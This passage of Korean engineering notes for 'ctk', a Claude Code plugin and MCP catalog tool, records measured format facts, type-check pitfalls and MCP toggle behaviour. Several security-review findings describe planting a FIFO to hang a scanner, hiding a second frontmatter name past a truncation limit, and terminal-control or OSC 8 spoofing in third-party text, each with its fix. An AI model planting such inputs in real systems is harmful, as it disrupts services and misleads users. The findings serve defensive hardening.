것이 여전히 정답이고**, `--allow-concurrent-sessions`는 그 대가(감사 무력화)를 알고 쓰는 탈출구다.

**부류를 타입으로 닫았다(재심 M2).** 축을 필수 필드로만 두면
`{ exact: "foo.json", attribution: "path_uuid" }`가 그대로 컴파일되는데 그것이 **이번 결함과
동형**이다. 판별 유니온으로 `path_uuid`는 `pattern`만, `preexisting_file`은 `exact`만 받게 했다.
파괴 실험으로 확인 — 잘못된 조합 3종(exact+path_uuid · 매처 없음 · pattern+preexisting_file)이
전부 컴파일에서 걸리고, 세 번째 축을 추가하면 **판정 두 자리가 동시에** 깨진다(TS2322 · TS2366).
한 자리만 고치면 다른 자리가 조용히 면제된다.

### 그래서 처방은 허용목록 항목 하나가 아니다

**쓰는 주체를 열거해 닫으려는 시도는 실패한다** — `gen/tree-audit.ts`가 이미 그렇게 적어 뒀고,
이번에 그 예언이 두 번째로 맞았다(2026-08-24는 세션 uuid 축, 오늘은 uuid도 pid도 아닌 하네스
자체 타이머). 클록이 하나 더 발견될 때마다 같은 PR을 쓰게 된다.

**막을 수 있는 것은 막고**(자식의 자동 갱신을 env로 끈다 — 능력을 주는 것이 아니라 빼앗는다),
**막을 수 없는 것은 귀속으로 등급화**하는 방향이 뿌리에 가깝다. 다만 등급화는 "위반을 위반이
아니게 만드는 스위치"이므로, 등급을 낮출 수 있는 경로를 **열거로 고정하고 타입으로 강제**해야
한다(패턴 확장 금지) — 그러지 않으면 다음 위반도 그리로 흘려보내려는 압력이 생긴다.

## `subagent_type`은 두 형태뿐이다 (B4-b 실측, 2026-08-28)

`Agent` tool_use의 `input.subagent_type` 값은 **`bare_name`과 `plugin_qualified` 둘뿐**이다.

| 형태 | 건수 | 비율 |
|---|---|---|
| `bare_name`(콜론 0) | 213 | 64.7% |
| `plugin_qualified`(콜론 1 · 세그먼트 정확히 2) | 116 | 35.3% |
| 콜론 2개 이상 | **0** | — |

- **관측 방법**: 이 머신의 트랜스크립트 810개 파일을 전수 순회해 `type: "tool_use"` · `name: "Agent"`
  블록의 `input.subagent_type`을 세었다(표본 329건 · 고유값 19개). 공백·`/`·`@`를 담은 값은 0건이다.
- **`Skill` 도구 입력과 같은 축이다** — `classifySkillInput`(plugin_qualified 22 / bare_name 15)이
  이미 같은 두 형태를 상수로 박아 두었다. 같은 이름·같은 구분자(`:`)를 쓴다.
- ⚠️ **`plugin_qualified`의 앞 세그먼트는 플러그인 *이름*이지 자산 id가 아니다.** 카탈로그의 번들
  에이전트 id는 `<이름>@<마켓플레이스>:agent:<이름>`(B1 D2)이므로 **두 값은 형태가 달라 절대
  일치하지 않는다.** 이것이 `subagent_attribution`의 `"resolved"`가 한 번도 생산된 적 없던 이유다.
- **파급**: 이름으로 되짚으므로 **같은 이름의 플러그인이 두 마켓플레이스에 있으면 후보가 둘이 된다.**
  "플러그인 이름은 유일하다"는 **미측정 전제**이므로 리졸버는 그것에 기대지 않고 후보가 정확히
  하나일 때만 잇는다(`core/usage/subagent-resolve.ts`). `bare_name` 64.7%는 대부분 하네스 내장
  에이전트라 후보 0건으로 남는다 — **그것이 정상이고 결함이 아니다.**
- ⚠️ **콜론 2개 이상이 0건이라고 첫 콜론으로 가르지 않는다.** 그러면 예상 밖 형태가 조용히
  매칭 실패로 삼켜진다. 세그먼트가 정확히 둘일 때만 취급한다(미측정 전제에 기대지 않는다).

## 플러그인 `.mcp.json`은 두 형태가 공존한다 (B1 인터뷰 실측, 2026-08-26)

`.mcp.json`을 가진 플러그인 중 **약 30%가 `mcpServers` 래퍼 없이 서버명을 최상위 키로 둔다**
(`{ "<서버명>": { "command": ..., ... } }`). 나머지 약 70%는 `{ "mcpServers": {...} }`다.

- ⚠️ **원래 적혀 있던 관측 방법이 틀렸다**(2026-08-28 정정). "최상위 키가 `mcpServers`
  하나뿐인지 센다"는 **래퍼형인데 추가 최상위 키를 가진 파일을 평면형으로 오분류한다.**
  올바른 판별은 **`mcpServers` 키가 있고 그 값이 객체인가**이고, 나머지 최상위 키는 서버가 아니다.
- **재측정(2026-08-28, B4-a 착수 전 · 설치 플러그인 66개 전수)**

  | 관측 | 값 |
  |---|---|
  | `.mcp.json` 보유 파일 | **17** |
  | └ 래퍼형(`mcpServers` 키 보유) | **14** — 그중 **3건은 추가 최상위 키를 함께 갖는다**(실측: `recommendedCategories`) |
  | └ 평면형(`mcpServers` 없음) | **3** |
  | 평면형이 `mcpServers` 키를 가진 경우 | **0건** — 판별 규칙이 이 머신에서 애매해지지 않는다 |
  | 최상위 값이 객체가 아닌 항목 · 파싱 실패 | **0건** |
  | **총 서버 정의 수** | **23** (파일 수 17과 다르다 — 한 파일이 여러 서버를 담는다) |
  | 같은 순회의 `hooks/` 보유 플러그인 | **16** (B4-a-2 판단 재료) |

- ⚠️ **파급이 바뀌었다.** 예전 서술은 "`mcpServers` 키만 읽는 파서는 그 30%에서 조용히 0건을
  낸다"였다. 실제 위험은 그 반대쪽이 더 크다 — **틀린 판별 규칙을 쓰면 래퍼형 3건에서
  `mcpServers`·`recommendedCategories`를 *서버 이름으로 읽어* 쓰레기 자산을 만든다.**
  "0건"(누락)뿐 아니라 "허위 건수"(과잉)도 같은 규칙에서 나온다.
- **관측이 도구를 의심하게 만든 사례다** — 정본에 적힌 방법을 그대로 쓴 첫 측정이
  "래퍼 11 / 평면 6"을 냈고, 판별을 고쳐 다시 재자 "래퍼 14 / 평면 3"이었다. **코드를 짜기 전에
  쟀기 때문에 파서가 아니라 문서에서 잡혔다.**
- **파급**: **`mcpServers` 키만 읽는 파서는 그 30%에서 조용히 0건을 낸다.** "없음"과 "실패"가
  같아진다(안전 원칙 7). 파서를 만들 때는 **두 형태를 가르고, 어느 쪽도 아니면 에러를 던진다.**
- 현재 ctk는 번들 MCP를 Asset으로 만들지 않으므로(「결정 7」) 아직 이 파서가 없다. **B4 대상.**

## 플러그인 번들 구성물은 5종이다 (B1 인터뷰 실측, 2026-08-26)

`skills/` · `commands/` · `agents/` · `hooks/` · `.mcp.json`.

- **관측 방법**: 활성 플러그인의 `installPath` 최상위를 전수 열거한다.
- **구조가 서로 다르다** — 스킬은 `skills/<이름>/SKILL.md`(디렉터리), 커맨드는 `commands/*.md`
  (평면), 에이전트는 `agents/*.md`. **하나의 워커로 추상화하면 건수가 어긋난다.**
- **커맨드의 중첩 디렉터리 이름 규약은 `unmeasured`다.** 중첩 사례가 존재하지만 그 항목이
  어떤 이름을 갖는지는 재지 않았다. **미측정은 통과가 아니다** — 편입 건수 판정에서 "아직
  실패일 수 있음"으로 센다.
- **파급**: ROADMAP은 오랫동안 3종(스킬·MCP·커맨드)만 적고 있었다. 에이전트와 훅이 빠져
  있었고, 그중 에이전트는 사람이 명시적으로 스폰하는 것이라 제품 문제 1의 정면 대상이다.

## `installed_plugins.json`의 `installPath`를 조립으로 대체하면 고아를 센다 (2026-08-26 실측)

| 관측 | 값 |
|---|---|
| `installPath`가 디스크에 실재 | **100%** |
| 마지막 세그먼트가 선언 `version`과 일치 | **100%** |
| 캐시에 버전 디렉터리가 둘 이상인 플러그인 | 약 15% |
| 버전 이름이 semver가 아닌 경우(해시·문자 그대로 `unknown`) | 약 20% |
| 그중 `installed_plugins.json`이 참조하는 것 | **0건 — 전부 고아** |

- **관측 방법**: 선언된 `installPath` 전량을 `existsSync`로 확인하고, 캐시 트리를 따로 훑어
  선언에서 참조되지 않는 버전 디렉터리를 센다.
- **파급**: `<cache>/<마켓>/<이름>/<버전>`을 **조립하면** ⓐ 문법 없는 세그먼트를 추측해야 하고
  ⓑ **고아를 설치된 것처럼 세어 편입 건수를 과대 계상한다.** 경로는 선언값을 그대로 읽는다.
- ⚠️ **그 대신 선언값은 검증 없이 들어온다** — 스키마가 `z.string()` + `.passthrough()`라
  절대경로인지도 `..`를 담는지도 보지 않는다. 그 값이 `readdirSync`의 루트가 되는 순간
  신뢰가 승격되므로 **`isAbsolute` + `realpath` 소속 확인을 순회 전에** 한다.

## 유니온에 값을 하나 더해도 컴파일이 깨지는 곳은 소수다 (2026-08-26 실측)

`AssetKind`(당시 4값)에 프로브 값 하나를 넣고 전체 `tsc -b`를 돌린 결과:

- 소비 지점 **23곳 중 컴파일 에러 3곳**(약 13%). 나머지는 **조용히 흘린다.**
- 걸린 셋: `Record<AssetKind, number>` 객체 리터럴 · exhaustive `switch` + 반환형에 `undefined`
  없음 · **손으로 베낀 4-리터럴 유니온을 받는 함수의 호출 인자**.
  ⚠️ 마지막 것은 **에러가 베낀 유니온의 선언부가 아니라 호출부에 뜬다.**
- **닿지 못하는 축이 있다** — HTML 문자열로 박은 `<option value="...">`는 타입 축이 전혀
  닿지 않는다. 그것은 런타임 테스트로 태워야 한다.

**파급**: `filter().length`·`if (kind === "x")`·경로 문자열 보간은 새 값을 전부 통과시킨다.
유니온이 자랄 예정이면 **소비 지점을 세고, 통과하는 것을 exhaustive 형태로 옮긴 뒤,
주입 게이트를 표준 명령에 등록한다.**

## pnpm 워크스페이스 사본에 타입을 주입할 때 게이트가 조용히 무효가 된다 (2026-08-26 실측)

저장소를 임시 디렉터리에 복사해 스키마에 프로브 값을 주입하고 `tsc -b`를 돌리는 게이트에서,
**패키지별 `node_modules`를 원본으로 심볼릭 링크했더니 주입이 아무 효과도 내지 않았다.**

| 시도 | 결과 |
|---|---|
| 패키지별 `node_modules` → **원본으로 심볼릭 링크** | `tsc -b` **EXIT=0 · 에러 0줄** |
| 패키지별 `node_modules` → **링크 구조를 `cp -R`로 복사** | **EXIT=2 · 에러 5줄 / 3파일** |

- **원인**: 워크스페이스 내부 링크가 `@ctk/<pkg> -> ../../../<pkg>`라는 **상대 심볼릭 링크**이고,
  상대 경로는 **심볼릭 링크의 실제 경로 기준**으로 해석된다. `node_modules` 전체를 원본으로
  링크하면 그 상대 경로가 **원본 트리로 되돌아간다** — **사본이 원본을 타입체크한다.**
- **파급**: 게이트가 "통과"를 보고하지만 아무것도 검사하지 않았다. **통과는 "검증됨"이 아니다.**
- **처방**: 게이트는 실행 전에 **양성 대조군**을 스스로 확인한다 —
  `realpath(사본/packages/<x>/node_modules/@<scope>/<y>)`가 **사본 안**을 가리키는지 단언하고,
  주입 전 기준선이 **에러 0**인지 확인한다. 둘 중 하나라도 아니면 게이트는 즉시 실패한다.
- 참고 비용: 이 저장소 전체 `tsc -b`는 사본에서 **약 2초**다. 게이트를 `verify`에 넣어도 싸다.

## `SKILL.md`가 FIFO면 `readFileSync`가 영구 블록된다 (B1 보안 심사 3차 M-1, 2026-08-27 실측)

번들 스캐너 둘(`scanBundledSkills`·`scanFlatMdKind`)의 M-1을 먼저 고쳤을 때, **세 번째
스캐너를 빠뜨렸다** — 독립 스킬 경로(`sources/skills.ts`의 `readSkillDir`)는 `lstat` 없이
`SKILL.md`를 바로 `readFileSync`했다. `SKILL.md` 자리에 FIFO를 심으면 그 호출이 **영구
블록**되고, 이 스캐너를 타는 세 도달 경로가 함께 멈춘다 — `ctk scan`(`collectSkills`) ·
`ctk gen`(`findSkillDirsById`) · `ctk web`의 자산 상세 조회(`classifyAssetDocState`, 동기
읽기 + 단일 이벤트 루프라 **서버 전체가 멈춘다**).

- **관측 방법**: 별도 프로세스로 스캐너를 실행하고 `spawnSync`로 **하드 데드라인**을 건
  뒤 `SKILL.md` 자리에 FIFO(`mkfifo`)를 심어 타임아웃(`SIGKILL`, `EXIT=137`)이 뜨는지 본다.
  ⚠️ **같은 프로세스에서는 관측·검증이 불가능하다** — 동기 블로킹 읽기가 이벤트 루프를 멈추므로
  그 프로세스 안에서 타임아웃을 걸 방법이 없다. 별도 프로세스 + 하드 데드라인이 유일한 축이다.
- **처방**: 세 스캐너의 판정을 `readForFrontmatterScan`(`probe/src/frontmatter-scan.ts`) 단일
  관문으로 모았다 — `statSync().isFile()`로 일반 파일이 아닌 것(FIFO·소켓·디바이스, 링크를
  따라간 최종 대상 기준)을 **열기 전에** 배제한다. `lstat`이 아니라 `stat`을 쓴 이유는 별도
  실측 사실(아래 이어지는 항목)에 있다.
- **파급**: 보안 심사 지적을 "파일과 줄번호"로 좁게 지시하면 **그 자리만 고치고 범위를 놓친다**
  (CLAUDE.md 안전 원칙 5). 독립 스킬은 번들보다 모집단이 크고 도달 경로가 셋이었다.

## frontmatter 스캔 절삭이 자산의 `name` 판정 자체를 바꿀 수 있다 (B1 보안 심사 3차 L-A, 2026-08-27 실측)

`parseSimpleFrontmatter`(`probe/src/frontmatter.ts`)는 닫는 `---`가 없으면 **파일 끝까지
소비하며 나중에 나온 같은 키로 덮어쓴다**(last-write-wins). frontmatter 스캔에는 64KB 상한
(`FRONTMATTER_SCAN_MAX_BYTES`, `probe/src/frontmatter-scan.ts`)이 있어 그보다 큰 파일은
**앞부분만 잘라 읽는다.**

- **실측**: 상한 밖(64KB 이후)에 두 번째 `name:` 줄을 심으면, **잘린 읽기와 안 잘린 읽기가
  서로 다른 `name`을 낸다.** 3차 심사 이전 주석은 "닫는 구획자가 없으면 빈 결과로 자연히
  처리된다"고 **주장**했으나 이 실측이 그것을 반증했다.
- **파급**: **잘림이 판정에 영향을 준다** — "이 파일이 자칭하는 이름"이 상한 유무에 따라
  달라지므로, 절삭된 파일의 frontmatter 판정은 신뢰할 수 없다. `readForFrontmatterScan`은
  `truncated: true`를 반환하고, 호출자는 이 플래그를 **삼키지 않고 건수를 세어**
  (`oversizeTruncated`) 노출해야 한다 — 삼키면 "없음"과 "잘려서 못 잼"이 같아진다(안전 원칙 7).
- **처방 방향**: 닫는 구획자 기준으로 자르거나(파서를 스트리밍으로 바꿔야 함, 이번엔 안 함),
  그 파일의 판정을 `unmeasured`로 남긴다. **B4 후속(L-A)으로 남아 있다** — 현재는 절삭 사실을
  건수로만 노출하고 판정 자체는 그대로 신뢰한다.

## 중첩 커맨드(`commands/<subdir>/*.md`)는 실재하지만 호출 이름은 미측정이다 (2026-08-27 실측)

플러그인 번들 `commands/` 아래 하위 디렉터리를 가진 사례가 **실재한다** — `scanFlatMdKind`는
그 디렉터리를 순회는 하되(`nestedUnmeasured` 카운터로만 존재를 센다), **하위 툴로 편입하지
않는다.** 실측 범위 밖으로 명시하고 미측정으로 남겼다(B1 계획서 §「범위 밖」).

- **관측 방법**: `commands/`의 top-level `Dirent.isDirectory()` 사례를 전수 세고, 이 머신의
  세션 기록(`session_search`)에서 그 중첩 경로가 어떤 이름으로 스폰됐는지 조회한다.
- **결과**: 평면 커맨드(`commands/*.md`)는 **`/plugin:command` 형태로 호출 기록에 남는 것을
  확인했다.** 중첩 커맨드(`commands/<subdir>/*.md`)가 `/plugin:subdir:command`인지,
  `/plugin:command`(하위 디렉터리 생략)인지, 아니면 다른 규약인지는 **이 머신 세션 기록에
  호출 흔적이 0건이라 확정할 수 없었다.**
- **파급**: 편입 건수·파서 설계가 이 규약에 의존한다 — 잘못 추측하면 두 커맨드가 같은 id로
  충돌하거나 계층 부모가 잘못 배정될 수 있다. **추측으로 넣지 않고 `unmeasured`로 남긴다**
  (CLAUDE.md: "추측이나 도움말 인용만으로는 넣지 않는다"). B4 이전 그 규약을 다루는 사람은
  더 넓은 세션 표본에서 먼저 재측정해야 한다.

## B4-c — `docs/workflow-assets.md` 부분 자동 생성 (2026-08-31 실측)

⚠️ **public 위생**: 아래 수치는 **표에 이미 커밋된 21자산**에 대한 것만 절대값으로 적고, 카탈로그
전체 규모·설치 목록은 **비율·상대 표현**으로만 쓴다(CLAUDE.md 「저장소 경계」).

### 조회 키 — `(kind, name)`은 이 머신에서 유일하지 않다

- **관측**: 표의 21자산 중 **5건**이 `(kind, name)` 2튜플로는 후보가 둘 이상이다(최대 4).
  `(kind, pluginName, name)` 3튜플로 바꾸면 **전부 정확히 1건**이 된다.
  실측 대조 — 2튜플 `[4,4,2,2,2]` → 3튜플 `[1,1,1,1,1]`.
- **관측 방법**: 카탈로그 인덱스를 `buildTupleIndex`에 태워 두 축의 후보 수를 나란히 센다
  (`packages/core/src/workflow-doc/index-3tuple.ts`). 키 문자열을 하드코딩하지 않고 `tupleKey()`를 거친다.
- **파급**: 2튜플로 짰다면 첫 `--check`가 `ambiguous`로 **exit 3**이 되어 커맨드가 아예 못 돈다.
  충돌 상대가 하필 그 문서가 지금의 「워크플로우 플러그인 — 제약 없음」 절 이전에 금지 목록으로 적어 두던 플러그인들이다.
  ⚠️ **정본(ROADMAP·계획서)이 "19건은 2튜플로 붙는다"고 적고 있었다** — 그 수는 플러그인 축으로
  이미 필터한 뒤의 값이었다. **착수 전에 정본의 전제를 코드로 확인한다**가 여기서 값을 했다.
- **선례**: `packages/core/src/usage/subagent-resolve.ts`(B4-b)가 같은 문제를 먼저 풀었다 —
  2단 맵 · `pluginNameFromId`(마지막 `@`) · "후보가 정확히 하나일 때만 잇는다" ·
  **같은 플러그인 안에서도 2건일 수 있음.** 알고리즘은 계승하되 입력을 `Asset[]`이 아니라
  **인덱스 행**으로 바꾼다(인덱스에는 `description`이 없어 열거 위험이 낮다).

### 문서 표기와 카탈로그 키가 어긋나는 축 — 오늘 정확히 2건

| 문서 표기 | 카탈로그 | 어긋난 축 |
|---|---|---|
| `Skill(oh-my-claudecode:plan)` | name이 `omc-plan` | **이름** — 카탈로그는 자칭 frontmatter `name`을 쓴다 |
| `Skill(claude-md-management:revise-claude-md)` | kind가 `command` | **유형** — 디스크가 `commands/*.md`다 |

나머지 19건은 `(kind, plugin, name)`으로 정확히 붙는다. omc 안에 `debug`·`verify`가 command와
skill 양쪽에 있으나 **문서가 `Skill(...)`로 적어 둔 덕에 kind가 모호성을 해소한다.**

### 카탈로그 인덱스에는 `description`이 없다

- **관측**: `catalog/index.json` 항목의 필드는 `id · kind · name · parent_asset_id? ·
  gen_state? · gen_content_sha256?`뿐이다. `description`은 자산별 `asset.json`에 있다.
- **파급**: 조회가 **2단**이 된다(인덱스 → id → `assetJsonPath` → `asset.json`). 동시에 이것이
  "열거하지 않는다"의 근거이기도 하다 — 인덱스만으로는 설명이 나오지 않으므로, 화이트리스트로
  좁힌 자산에 대해서만 본문을 읽으면 된다.
- ⚠️ **첫 측정이 전부 `(없음)`이었다** — 인덱스에서 `description`을 찾았기 때문이다.
  **결과가 전부 같거나 전부 0이면 대상이 아니라 도구를 의심한다.**

### 설명 길이 모집단 (표의 21자산)

최대 **172자** · 중앙값 **73** · 최소 **49**. 자산 3개를 담은 최대 행의 합은 **329자**.
⚠️ **오늘의 표본은 자산당 상한(200)에도 셀 총합 상한(400)에도 닿지 않는다** — 절단·공정 분배
경로는 **실제 데이터로 태울 수 없고 합성 주입으로만 검증된다.** "미측정"이 아니라 "모집단이
상한 아래"이지만, 상류 설명이 길어지면 그때 처음 도는 코드다.

### 마크다운 표 — GFM에서 백틱은 `|`를 보호하지 않는다

- **관측**: `` | a | `x|y` | b | ``는 **4셀로 렌더된다.** 셀 안에 `|`를 넣는 유일한 방법은 `\|`다.
- **파급**: "백틱 안 파이프는 무시"하는 직관적 구현은 **렌더러와 다르게 세어** 셀 경계 판정이
  어긋난다. 경계 스캐너는 백틱을 보지 않아야 한다.
- **관련**: 표 행 `| a | b |`에서 **마지막 `|`는 행을 닫는 파이프**다. "마지막 `|` 이후"를
  치환 구간으로 잡으면 **빈 문자열**을 치환하게 된다 — 치환할 곳은 **마지막 두 파이프 사이**다.

### JS `\s`는 ESC·BEL을 매치하지 않는다

- **관측**: `\s`는 공백·탭·개행류만 본다 — `U+001B`(ESC)·`U+0007`(BEL)에 매치하지 않는다.
- **파급**: 마크다운 이스케이프(`& \ | < >`)와 공백 접기만으로는 **터미널 제어문자·bidi
  오버라이드·제로폭**이 통과한다. 서드파티 원문을 문서나 터미널로 내보내는 경로는 그 축을
  **별도로 제거**해야 한다(OSC 8 하이퍼링크 위장이 실증됐다).
- ⚠️ **제거 범위에 넣으면 안 되는 것이 둘 있다** — **U+200D(ZWJ)**는 지우면 ZWJ 이모지가
  깨지고, **U+200C(ZWNJ)**는 페르시아어·힌디어 정서법에 필수다(빼면 단어 의미가 바뀐다).
  거꾸로 **U+061C**는 RLM의 아랍어 대응이라 Bidi_Control을 덮으면서 빠뜨리기 쉽다.

### `docs/**`의 위생 축 — 경로 표기는 정상이고 설치 목록 축이 무방비였다

- **관측**: `docs/*.md`·`README.md`·`ROADMAP.md`에서 물결 홈 표기는 **27건**이고 전부
  `~/.claude.json` 같은 정당한 설정 경로 관습이다(사용자명 없음). 마켓플레이스 자산 id 형태는
  **4회 출현 / 고유 2개**이고 둘 다 형식을 서술한 자리표시자다. machine_id·스냅샷 파일명은 0건.
- **파급**: 문서 전문에 **경로 축까지 걸면 오늘 통과하는 파일이 새로 빨개진다**(과잉 차단).
  축을 **호출부가 선언**하게 하고 문서 전문은 설치 목록 축만, 생성 산출물·화면 출력은 전 축을 본다.
- ⚠️ **`scripts/hygiene-check.mjs`가 경로 축을 본다는 근거는 부분적으로만 성립한다** — 그 스크립트와
  `findRawPathLeaks`의 정규식이 다르고(부정 lookbehind 유무), "실행 머신의 홈·hostname 리터럴" 축은
  **CI 러너에서는 아무것도 지키지 않는다**(그 머신 값으로 계산되기 때문). **정본의 전제도 축이다.**

## R7 — MCP 프로젝트별 토글의 쓰기 전제 (2026-10-12 실측, CLI 2.1.296 · 무료)

**관측 방법(공통)**: `env -i HOME=$T/home` 격리 홈 · 합성 stdio 서버(`command`는 `true`·`echo`) · 유료 호출 0회.
`$T`는 임시 디렉터리이고 실험 뒤 삭제했다. 실제 `~/.claude.json`·실제 프로젝트는 쓰지 않았다.
「설정·상태 파일」 절의 **두 축·두 키**(F1)는 위에 이미 있으므로 여기서 반복하지 않는다.

### 우선순위와 표시 — 승인 축은 trust에 따라 조용히 무시된다

- **관측**: `.mcp.json` 서버가 **미승인**이면 `disabledMcpServers`에 있어도 **Pending**으로 뜬다(Disabled가
  아니다 — 승인 판정이 먼저다). 승인됐고 `disabledMcpServers`에 있으면 Disabled다. `enabledMcpjsonServers`와
  `disabledMcpjsonServers`에 동시에 있으면 **Rejected**(거부 우선). user 설정이 거부하고 local 설정이 승인하면
  병합 뒤 **Rejected**다. `enableAllProjectMcpServers: true`와 거부가 겹치면 목록에서 숨겨진다.
  **trust 미수락** 프로젝트에서는 local/project 설정의 승인이 **무시돼 Pending**이다 —
  `hasTrustDialogAccepted`를 `false`에서 `true`로 바꾸자 승인이 적용됐다. user 설정의 승인은 trust와 무관했다.
- **플러그인 서버**: `disabledMcpServers`에서 **`plugin:<plugin>:<server>`** 형태만 매칭된다. 베어 서버명은 무효다
  (합성 로컬 마켓플레이스 플러그인으로 관측).
- **파급**: 승인 축 쓰기는 "썼다 ≠ 적용됐다"다 — 쓴 뒤 검증이 필요하다. `Pending`은 표시일 뿐 미기동이 아니다 — 아래 「실행 시점 확인 — 승인 대기(Pending)」 절. 이번 R7 범위는 승인 축을 쓰지 않는다
  (`disabledMcpServers` 한 키만 쓴다).

### 프로젝트 키 — 틀리면 조용한 no-op

- **관측**: git 저장소 안에서는 키가 **git 루트의 realpath**다 — 하위 디렉터리에서 실행해도 루트 키를 쓴다.
  git 밖에서는 키가 **cwd 그 자체**다(상위 디렉터리 키를 상속하지 않는다).
- **관측**: realpath가 아닌 키(macOS `/tmp` → `/private/tmp`)로 쓴 엔트리는 **무시되고 오류가 없다.**
  `{disabledMcpServers: [...]}` 한 키만 있는 엔트리도 유효하다.
- **관측 (대소문자)**: `$HOME`이 git 저장소인 상태에서 그 하위 비-저장소 디렉터리에서 실행하면 키는 **`$HOME`**이다
  (가장 가까운 `.git`으로 접힌다). `$T/casedir`로 들어가 디스크상 `$T/CaseDir`인 경우 키는 **`$T/CaseDir`**(디스크의
  대소문자)다. Node의 `realpathSync`(JS 구현)는 입력한 대소문자를 유지하고 `realpathSync.native`는 디스크 대소문자를
  돌려준다 — ctk는 `.native`를 쓴다.
- **파급**: ctk는 키를 **계산해 만들지 않는다.** `projects`에 이미 있는 키만 대상으로 한다. 키를 계산하면
  "쓰기 성공 · 효과 0"이 나온다(안전 원칙 7). 그래서 `ctk mcp`는 키가 없으면 거부하고, 프로젝트가 하나도 없으면
  그렇다고 출력한다.

### 키는 누가 만드는가

- **관측**: `claude mcp add-json -s user`는 `projects` 엔트리를 **만들지 않는다.** `-s local`(또는 그 디렉터리에서
  세션을 여는 것)은 만든다. 이 키로 ctk가 할 수 있는 것은 "있으면 쓴다"뿐이다.
- **관측 (CLI 쓰기 목록)**: `mcp add -s user`는 루트 `mcpServers`와 백업을 쓴다. `mcp add -s local`은
  `projects[<realpath>]`를 만들고 기본 필드로 **빈** `enabledMcpjsonServers`·`disabledMcpjsonServers`를 넣는다.
  `mcp add -s project`는 `<project>/.mcp.json`만 쓴다. `mcp reset-project-choices`는 `disabledMcpServers`를 남긴다.
  **CLI에는 `enable`/`disable` 서브명령이 없다** — 토글은 대화형 `/mcp`에만 있다.
- **관측 (읽기처럼 보이는 쓰기)**: `claude mcp list`는 레거시 승인 키가 있으면 `<project>/.claude/settings.local.json`로
  옮기고 원래 키를 **삭제**하며 백업을 만들고, `$HOME/.config/git/ignore`에 `**/.claude/settings.local.json`을 더한다.
  이주 대상이 없으면 `.claude.json`은 바뀌지 않는다.
- **파급**: `claude mcp list`·`get`을 쓰기 뒤 검증으로 쓰면 감사 루트 밖을 쓴다. ctk는 그 명령을 검증 수단으로 쓰지 않는다.
  ctk가 레거시 위치에 승인 키를 쓰면 다음 CLI 실행이 그 키를 옮겨 버린다.

### 직렬화 — 바이트가 같아야 쓴다

- **관측**: 실제 `.claude.json`과 CLI 백업 6개 전부 `JSON.stringify(v, null, 2)`로 왕복했다(**끝 개행 없음**).
  `+"\n"`을 붙이면 전부 불일치했다.
- **파급**: ctk는 이 조건이 아니면 `claude_json_format_unrecognized`로 거부한다(첫 다른 바이트의 오프셋을 함께 낸다).
  바이트 단위 동일도 요구한다 — 잘못된 UTF-8은 U+FFFD로 디코드되어 **조용히 다시 쓰이기** 때문이다.
  파싱된 값을 다시 직렬화해 쓰지 않는다(원문 `JSON.parse` 값만 쓴다).

### CLI의 쓰기 방식 — 흉내 낼 수 있는 것과 없는 것

- **관측 (번들 판독)**: 임시파일 `.tmp.<pid>.<12 hex>` → rename, **심볼릭 링크 경유 쓰기를 거부**, 기존 권한을 보존한다.
  ⚠️ 링크 거부는 실행으로 재 보니 **project·local 설정에만** 해당했다 — 아래 「`claude plugin`의 심볼릭 링크 설정 쓰기」.
  백업은 `<name>.backup.<epoch ms>`이고 일정 간격 이상일 때만 만들며 **최대 5개**를 유지한다.
  `storage_v5_backend` 문자열이 있어 설정 저장 백엔드가 바뀔 수 있다 — **`.claude.json`이 영구 정본이라는 보장은 없다.**
- **파급**: 공용 `atomicWriteFile`(R7 이전)에는 심볼릭 링크 거부와 쓰기 직전 변경 감지(CAS)가 없었다.
  R7은 이 둘을 `.claude.json` 토글 경로에만 따로 둔다. CLI 업데이트마다 첫 `scan`이나 실측으로 `storage` 이행 여부를 다시 본다.

### 오라클 — AC-R7-5 (순서 그대로, 각 EXIT=0 — 예외는 표기)

```text
claude mcp add-json -s user synthetic-echo …        EXIT=0
claude mcp add-json -s local synthetic-local …      EXIT=0
ctk init → ctk scan → ctk mcp                       EXIT=0   (프로젝트 1건 나열)
ctk mcp disable --asset synthetic-echo              EXIT=0
claude mcp get synthetic-echo                       EXIT=0   "Status: ⊘ Disabled for this project (re-enable via /mcp)"
ctk mcp enable --asset synthetic-echo               EXIT=0
claude mcp get synthetic-echo                       EXIT=0   Disabled 상태 없음
ctk rollback --last                                 EXIT=1   FAIL mcp_toggle_refused + 반대 명령 출력
```

- **파급**: `enable` 뒤에도 엔트리는 **`"disabledMcpServers": []`**로 남는다 — 지우지 않는 것이 의도다.
  빈 목록은 아무것도 끄지 않는다.
- **파급**: `ctk rollback`은 토글을 되돌리지 않는다. 거부하면서 반대 명령을 찍는다 — 되돌림은 한 방향 명령이다.

### 위험과 한계 — 문서화하고 고치지 않음

- **CAS → rename 창**: 프로세스 간 락이 없다. 재읽기와 rename 사이에 다른 쓰기가 끼면 그 쓰기는 사라진다.
  CLI도 같은 창을 가진다.
- 그 창에서 **심볼릭 링크로 바뀌면** 그 링크가 교체되고, 링크의 대상은 건드리지 않는다.
- **무관한 프로젝트의 깨진 `.mcp.json`**이 독립 서버 토글을 막는다(`scan`과 같은 fail-closed).
- **R7 이전 ctk**가 다른 머신에 있으면 동기화된 `toggle_mcp_project` journal 줄에서 throw한다. **모든 머신을 올릴 때까지** 그렇다.
- 토글의 백업 실행도 `pruneBackupRuns`(keep=10)의 개수에 든다. 그래서 이전 `move`의 백업을 밀어낼 수 있고,
  그 뒤 그 `move`의 `rollback --last`는 백업이 없어 fail-closed로 막힌다.
- 토글이 journal의 **마지막 기록**이면 그보다 앞선 `move`의 `rollback --last`가 막힌다.

### 실행 시점 확인 — 꺼진 서버는 세션이 띄우지 않는다 (2026-10-13, 과금 0)

- **관측 방법**: 실제 `HOME` + `CLAUDE_CONFIG_DIR=$T/cfg`(ctk는 `CTK_CONFIG_DIR=$T/cfg`로 같은 `.claude.json`을 본다).
  실행되면 마커 파일을 남기고 끝나는 stdio 서버 A·B를 user 스코프로 추가 → `ctk mcp disable --asset A` →
  그 프로젝트에서 `claude -p … --model haiku --max-budget-usd 0.10` 1회.
- **관측**: 모델 호출은 인증 만료로 실패했다(`total_cost_usd: 0`, 4.77초 — 모델이 돌지 않았다). 그러나 세션은
  **모델 호출 전에 MCP 서버를 띄웠고, 마커는 B만 생겼다**(A 없음). 세션 뒤 `disabledMcpServers`는 `["A"]` 그대로였다.
- **파급**: `mcp get`의 표시만이 아니라 **실행 시점에도** ctk가 쓴 `disabledMcpServers`가 지켜진다. 이 확인에는
